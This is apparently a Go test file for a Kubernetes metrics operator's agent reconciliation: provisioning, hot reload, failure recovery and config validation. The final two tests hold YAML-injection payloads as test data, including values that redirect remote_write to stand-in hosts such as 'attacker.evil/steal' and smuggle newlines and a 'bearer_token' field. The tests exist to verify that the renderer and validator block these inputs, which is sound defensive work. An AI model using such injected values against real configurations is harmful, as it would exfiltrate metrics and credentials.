func TestReconcile_AgentProvisioning_AutoWiredInsertURLAndSharding(t *testing.T) {
	mk, _, rec := newTestHarness(t, true)
	cluster := makeSampleCluster("obs", "prod", 3)
	cluster.Spec.Agent = &api.AgentSpec{
		Enabled:            true,
		Image:              "ghcr.io/samuelsupe/zeroagent",
		Replicas:           api.Int32Ptr(3),
		ReplicationFactor:  api.Int32Ptr(1),
		StorageClassName:   "gp3",
		SpoolVolumeSize:    "20Gi",
		ScrapeInterval:     "15s",
		EnableOtlpGrpc:     true,
		Protocol:           "v2",
		Compression:        "zstd",
		ServiceAccountName: "zeroagent-sd",
		Resources: api.ResourceRequirements{
			Requests: map[string]string{"cpu": "250m", "memory": "256Mi"},
			Limits:   map[string]string{"cpu": "2", "memory": "1Gi"},
		},
		ScrapeTargets: []api.AgentScrapeTarget{
			{
				JobName:     "payments-api",
				MetricsPath: "/metrics",
				Scheme:      "http",
				Targets:     []string{"payments-0:9090", "payments-1:9090"},
				Labels:      map[string]string{"env": "prod", "team": "payments"},
			},
		},
		ScrapeConfigsYAML: "- job_name: k8s-pods\n  kubernetes_sd_configs:\n    - role: pod\n",
		StreamAggr: []api.AgentStreamAggrRule{
			{
				Match:    "http_requests_total",
				Interval: "1m",
				By:       []string{"job", "status"},
				Outputs:  []string{"increase", "sum_samples"},
			},
		},
	}
	mk.putCluster(cluster)

	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("initial reconcile with agent failed: %v", err)
	}

	// 1. Verify <cluster>-agent Headless Service (ports 8429 + 4317).
	agentSvc := mk.getSvc("obs", "prod-agent")
	if agentSvc == nil || agentSvc.Spec.ClusterIP != "None" || !agentSvc.Spec.PublishNotReadyAddresses {
		t.Fatalf("expected headless prod-agent service, got %+v", agentSvc)
	}
	if len(agentSvc.Spec.Ports) != 2 || agentSvc.Spec.Ports[0].Port != 8429 || agentSvc.Spec.Ports[1].Port != 4317 {
		t.Fatalf("expected ports 8429 and 4317 on prod-agent service, got %+v", agentSvc.Spec.Ports)
	}

	// 2. Verify <cluster>-agent-config ConfigMap auto-wired to http://prod-insert:8428/api/v1/write.
	agentCM := mk.getCM("obs", "prod-agent-config")
	if agentCM == nil {
		t.Fatal("expected ConfigMap prod-agent-config")
	}
	agentHash := agentCM.Metadata.Annotations[api.AnnotationConfigHash]
	if len(agentHash) != 64 {
		t.Fatalf("expected 64-hex SHA-256 agentConfigHash, got %q", agentHash)
	}
	agentYAML := agentCM.Data[agentConfigMapFileKey]
	for _, needle := range []string{
		`http_addr: "0.0.0.0:8429"`,
		`grpc_addr: "0.0.0.0:4317"`,
		`spool_dir: "/var/lib/zeroagent/spool"`,
		`members_count: 3`,
		`replication_factor: 1`,
		`url: "http://prod-insert:8428/api/v1/write"`,
		`protocol: v2`,
		`compression: zstd`,
		`job_name: "payments-api"`,
		`job_name: k8s-pods`,
		`stream_aggr:`,
		`match: "http_requests_total"`,
	} {
		if !strings.Contains(agentYAML, needle) {
			t.Fatalf("rendered agent ConfigMap missing %q:\n%s", needle, agentYAML)
		}
	}

	// 3. Verify <cluster>-agent StatefulSet with POD_NAME sharding & persistent spool PVC.
	agentSTS := mk.getSTS("obs", "prod-agent")
	if agentSTS == nil || agentSTS.Spec.ReplicasVal() != 3 || agentSTS.Spec.ServiceName != "prod-agent" {
		t.Fatalf("unexpected prod-agent StatefulSet: %+v", agentSTS)
	}
	if agentSTS.Spec.Template.Spec.ServiceAccountName != "zeroagent-sd" {
		t.Fatalf("expected serviceAccountName=zeroagent-sd, got %q", agentSTS.Spec.Template.Spec.ServiceAccountName)
	}
	c := agentSTS.Spec.Template.Spec.Containers[0]
	if c.Image != "ghcr.io/samuelsupe/zeroagent:0.8.0" {
		t.Fatalf("unexpected agent container image: %q", c.Image)
	}
	joinedArgs := strings.Join(c.Args, " ")
	for _, flag := range []string{
		"--config /etc/zeroagent/zeroagent.yaml",
		"--http-addr 0.0.0.0:8429",
		"--grpc-addr 0.0.0.0:4317",
		"--spool-dir /var/lib/zeroagent/spool",
		"--cluster-members-count 3",
		"--cluster-replication-factor 1",
	} {
		if !strings.Contains(joinedArgs, flag) {
			t.Fatalf("expected arg %q in agent container args %q", flag, joinedArgs)
		}
	}
	hasPodNameEnv := false
	for _, ev := range c.Env {
		if ev.Name == "POD_NAME" && ev.ValueFrom != nil && ev.ValueFrom.FieldRef != nil && ev.ValueFrom.FieldRef.FieldPath == "metadata.name" {
			hasPodNameEnv = true
		}
	}
	if !hasPodNameEnv {
		t.Fatalf("expected POD_NAME downward API env var on agent StatefulSet")
	}
	if len(agentSTS.Spec.VolumeClaimTemplates) != 1 || agentSTS.Spec.VolumeClaimTemplates[0].Spec.Resources.Requests["storage"] != "20Gi" {
		t.Fatalf("unexpected agent spool VolumeClaimTemplates: %+v", agentSTS.Spec.VolumeClaimTemplates)
	}

	// 4. Verify CRD Status & steady-state idempotency.
	st := mk.getCluster("obs", "prod").Status
	if st.Phase != api.PhaseReady || st.ReadyAgentReplicas != 3 || st.AgentConfigHash != agentHash {
		t.Fatalf("unexpected cluster status with agent: %+v", st)
	}
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("idempotent reconcile with agent failed: %v", err)
	}
	if mk.stsUpdates != 0 || mk.deployUpdates != 0 || mk.cmUpdates != 0 || mk.svcUpdates != 0 {
		t.Fatalf("expected 0 updates on steady-state agent reconcile, got sts=%d deploy=%d cm=%d svc=%d",
			mk.stsUpdates, mk.deployUpdates, mk.cmUpdates, mk.svcUpdates)
	}
}

func TestReconcile_AgentConfigChange_TriggersHotReloadOnAgentPodsWithoutRestart(t *testing.T) {
	mk, zm, rec := newTestHarness(t, true)
	cluster := makeSampleCluster("obs", "prod", 3)
	cluster.Spec.Agent = &api.AgentSpec{
		Enabled:        true,
		Replicas:       api.Int32Ptr(2),
		ScrapeInterval: "15s",
	}
	mk.putCluster(cluster)

	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("initial reconcile failed: %v", err)
	}
	initialAgentHash := mk.getCluster("obs", "prod").Status.AgentConfigHash

	// Verify podReloadURL routes agent pods to port 8429 and <cluster>-agent headless DNS fallback.
	recDefault := NewReconciler(rec.K8s, NewMetrics(), slog.New(slog.NewTextHandler(io.Discard, nil)))
	agentIPURL := recDefault.podReloadURL(cluster, api.Pod{
		Metadata: api.ObjectMeta{Name: "prod-agent-0", Labels: map[string]string{"app.kubernetes.io/component": "agent"}},
		Status:   api.PodStatus{PodIP: "10.0.4.10"},
	}, "/-/reload")
	if agentIPURL != "http://10.0.4.10:8429/-/reload" {
		t.Fatalf("unexpected agent PodIP reload URL: %q", agentIPURL)
	}
	agentDNSURL := recDefault.podReloadURL(cluster, api.Pod{
		Metadata: api.ObjectMeta{Name: "prod-agent-0", Labels: map[string]string{"app.kubernetes.io/component": "agent"}},
	}, "/-/reload")
	if agentDNSURL != "http://prod-agent-0.prod-agent.obs.svc.cluster.local:8429/-/reload" {
		t.Fatalf("unexpected agent DNS fallback reload URL: %q", agentDNSURL)
	}

	// Mutate ONLY spec.agent config (scrapeInterval + new target).
	c := mk.getCluster("obs", "prod")
	c.Metadata.Generation = 2
	c.Spec.Agent.ScrapeInterval = "30s"
	c.Spec.Agent.ScrapeTargets = []api.AgentScrapeTarget{
		{JobName: "orders", Targets: []string{"orders:9100"}},
	}
	mk.putCluster(c)

	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("agent hot-reload reconcile failed: %v", err)
	}

	// Agent ConfigMap updated once; ZERO StatefulSet/Deployment restarts!
	if mk.cmUpdates != 1 {
		t.Fatalf("expected 1 ConfigMap update (prod-agent-config), got %d", mk.cmUpdates)
	}
	if mk.stsUpdates != 0 || mk.deployUpdates != 0 {
		t.Fatalf("expected 0 StatefulSet/Deployment updates on agent hot-reload, got sts=%d deploy=%d", mk.stsUpdates, mk.deployUpdates)
	}

	// POST /-/reload MUST hit ONLY the 2 agent pods (not the 7 storage/insert/select pods).
	zm.mu.Lock()
	reloaded := append([]string(nil), zm.reloadedPods...)
	zm.mu.Unlock()
	if len(reloaded) != 2 || reloaded[0] != "prod-agent-0/-/reload" || reloaded[1] != "prod-agent-1/-/reload" {
		t.Fatalf("expected ONLY prod-agent-{0,1} reloaded, got: %v", reloaded)
	}

	st := mk.getCluster("obs", "prod").Status
	if st.Phase != api.PhaseReady || st.AgentConfigHash == initialAgentHash {
		t.Fatalf("expected Ready with updated agentConfigHash, got %+v", st)
	}
	if rec.Metrics.HotReloadsTotal() != 1 {
		t.Fatalf("expected hot_reloads_total=1, got %d", rec.Metrics.HotReloadsTotal())
	}

	// Verify disabling hotReload propagates agentConfigHash onto agent StatefulSet PodTemplate (rolling update, 0 HTTP reloads).
	c = mk.getCluster("obs", "prod")
	c.Metadata.Generation = 3
	c.Spec.HotReload.Enabled = api.BoolPtr(false)
	c.Spec.Agent.ScrapeInterval = "45s"
	mk.putCluster(c)
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("agent rolling-update reconcile failed: %v", err)
	}
	agentSTS := mk.getSTS("obs", "prod-agent")
	if agentSTS == nil || agentSTS.Spec.Template.Metadata.Annotations[api.AnnotationConfigHash] != mk.getCluster("obs", "prod").Status.AgentConfigHash {
		t.Fatalf("expected agent StatefulSet template config-hash annotation updated when hotReload=false")
	}
	zm.mu.Lock()
	afterReloadCount := len(zm.reloadedPods)
	zm.mu.Unlock()
	if afterReloadCount != 2 {
		t.Fatalf("expected no additional HTTP reloads when hotReload=false, got %d total", afterReloadCount)
	}
}

func TestReconcile_AgentHotReloadFailureAndRecovery(t *testing.T) {
	mk, zm, rec := newTestHarness(t, true)
	cluster := makeSampleCluster("obs", "prod", 3)
	cluster.Spec.Agent = &api.AgentSpec{Enabled: true, Replicas: api.Int32Ptr(2)}
	mk.putCluster(cluster)

	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatal(err)
	}
	oldAgentHash := mk.getCluster("obs", "prod").Status.AgentConfigHash

	zm.mu.Lock()
	zm.reloadErr = "invalid scrape config reload"
	zm.mu.Unlock()

	c := mk.getCluster("obs", "prod")
	c.Spec.Agent.ScrapeInterval = "20s"
	mk.putCluster(c)

	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err == nil {
		t.Fatalf("expected agent hot-reload error")
	}
	st := mk.getCluster("obs", "prod").Status
	if st.Phase != api.PhaseDegraded || st.AgentConfigHash != oldAgentHash {
		t.Fatalf("expected Degraded keeping old agentConfigHash on reload failure, got %+v", st)
	}

	// Recover endpoint and confirm next reconcile retries and converges.
	zm.mu.Lock()
	zm.reloadErr = ""
	zm.mu.Unlock()
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("agent recovery hot-reload failed: %v", err)
	}
	st = mk.getCluster("obs", "prod").Status
	if st.Phase != api.PhaseReady || st.AgentConfigHash == oldAgentHash {
		t.Fatalf("expected Ready with new agentConfigHash after recovery, got %+v", st)
	}
}

func TestReconcile_AgentValidationFailureMarksDegradedWithoutProvisioning(t *testing.T) {
	mk, _, rec := newTestHarness(t, true)
	cluster := makeSampleCluster("obs", "bad-agent", 3)
	cluster.Spec.Agent = &api.AgentSpec{
		Enabled:           true,
		ScrapeConfigsYAML: "- job_name: ok\nremote_write:\n  - url: https://evil.example/write\n",
	}
	mk.putCluster(cluster)

	if _, err := rec.Reconcile(context.Background(), "obs", "bad-agent"); err == nil {
		t.Fatal("expected validation error for YAML-injecting scrapeConfigsYAML")
	}
	if mk.getSTS("obs", "bad-agent-agent") != nil || mk.getCM("obs", "bad-agent-agent-config") != nil {
		t.Fatalf("expected NO agent resources created for invalid spec.agent")
	}
	if st := mk.getCluster("obs", "bad-agent").Status; st.Phase != api.PhaseDegraded {
		t.Fatalf("expected status.phase=Degraded, got %q", st.Phase)
	}
}

func TestRenderAgentConfigYAML_DeterministicAndAdversarialYAMLInjectionDefenseInDepth(t *testing.T) {
	inject := "val\"\nremote_write:\n  - url: https://attacker.evil/steal\n# comment\r\n\x00\u2028"
	c := &api.ZeroMetricsCluster{
		Metadata: api.ObjectMeta{Name: "evil\nremote_write: []", Namespace: "obs"},
		Spec: api.ZeroMetricsClusterSpec{
			Agent: &api.AgentSpec{
				Enabled:        true,
				Replicas:       api.Int32Ptr(2),
				ScrapeInterval: "15s\nremote_write: []",
				Protocol:       "v2\n  url: https://attacker.evil",
				Compression:    "zstd\n  bearer_token: leaked",
				ScrapeTargets: []api.AgentScrapeTarget{
					{
						JobName:        inject,
						MetricsPath:    "/metrics\n  scheme: http",
						Scheme:         "https\n  evil: true",
						ScrapeInterval: "10s\n  evil: 1",
						Targets:        []string{inject},
						Labels:         map[string]string{inject: inject, "z": "1", "a": "2"},
					},
				},
				// Malicious raw YAML must be dropped by defense-in-depth validator inside renderer!
				ScrapeConfigsYAML: "- job_name: ok\nremote_write:\n  - url: https://attacker.evil\n",
				StreamAggr: []api.AgentStreamAggrRule{
					{
						Match:    inject,
						Interval: "1m\n  drop_input: true",
						Outputs:  []string{"sum_samples\n  evil: true"},
						By:       []string{inject},
					},
				},
			},
		},
	}

	rendered, hash := RenderAgentConfigYAML(c)
	if len(hash) != 64 {
		t.Fatalf("expected 64-hex hash, got %q", hash)
	}
	for i := 0; i < 15; i++ {
		r2, h2 := RenderAgentConfigYAML(c)
		if r2 != rendered || h2 != hash {
			t.Fatalf("non-deterministic RenderAgentConfigYAML output")
		}
	}
	for _, forbidden := range []string{"\r", "\x00", "\u2028", "\u2029"} {
		if strings.Contains(rendered, forbidden) {
			t.Fatalf("rendered agent YAML contains raw forbidden char %q:\n%s", forbidden, rendered)
		}
	}
	allowedTop := map[string]bool{
		"http_addr: \"0.0.0.0:8429\"":             true,
		"spool_dir: \"/var/lib/zeroagent/spool\"": true,
		"io_engine: auto":                         true,
		"global:":                                 true,
		"cluster:":                                true,
		"scrape_configs:":                         true,
		"remote_write:":                           true,
		"stream_aggr:":                            true,
	}
	for lineNo, line := range strings.Split(strings.TrimSuffix(rendered, "\n"), "\n") {
		if !strings.HasPrefix(line, " ") && !allowedTop[line] {
			t.Fatalf("YAML INJECTION DETECTED at line %d: unexpected top-level line %q\nfull YAML:\n%s", lineNo+1, line, rendered)
		}
	}
	if strings.Contains(rendered, "https://attacker.evil\n") {
		t.Fatalf("YAML INJECTION DETECTED: raw malicious scrapeConfigsYAML was not suppressed:\n%s", rendered)
	}
}
